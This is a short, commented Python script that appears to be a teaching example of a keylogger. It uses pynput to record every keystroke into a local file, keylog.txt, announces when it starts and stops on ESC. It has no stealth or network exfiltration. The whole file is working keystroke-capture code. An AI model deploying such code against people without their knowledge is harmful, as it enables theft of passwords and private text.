# Import the keyboard listener from the pynput library
from pynput import keyboard

# Import datetime to generate timestamps
from datetime import datetime

# File where keystrokes will be stored
log_file = "keylog.txt"



def format_key(key):
   
    key = str(key)

    # Remove quotation marks from normal characters. Converts special keys into readable text.
    key = key.replace("'", "")

    if key == "Key.space":
        return " "
    elif key == "Key.enter":
        return "[ENTER]\n"
    elif key == "Key.tab":
        return "[TAB]"
    elif key == "Key.backspace":
        return "[BACKSPACE]"
    elif "Key" in key:
        return f"[{key}]"
    else:
        return key

# This function captures keys and writes it in log file
def write_to_log(key):
    

    formatted_key = format_key(key)

    with open(log_file, "a") as file:
        file.write(f"{formatted_key}")

# This function runs whenever a key is pressed.
def on_press(key):

    write_to_log(key)

# This function stops the keylogger when the ESCAPE key is pressed
def on_release(key):
   
    if key == keyboard.Key.esc:
        print("Keylogger stopped. Data saved in keylog.txt file.")
        return False


def start_keylogger():

    print("Keylogger started...")
    print("Press ESC to stop.")

    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()


# Run the keylogger
if __name__ == "__main__":
    start_keylogger()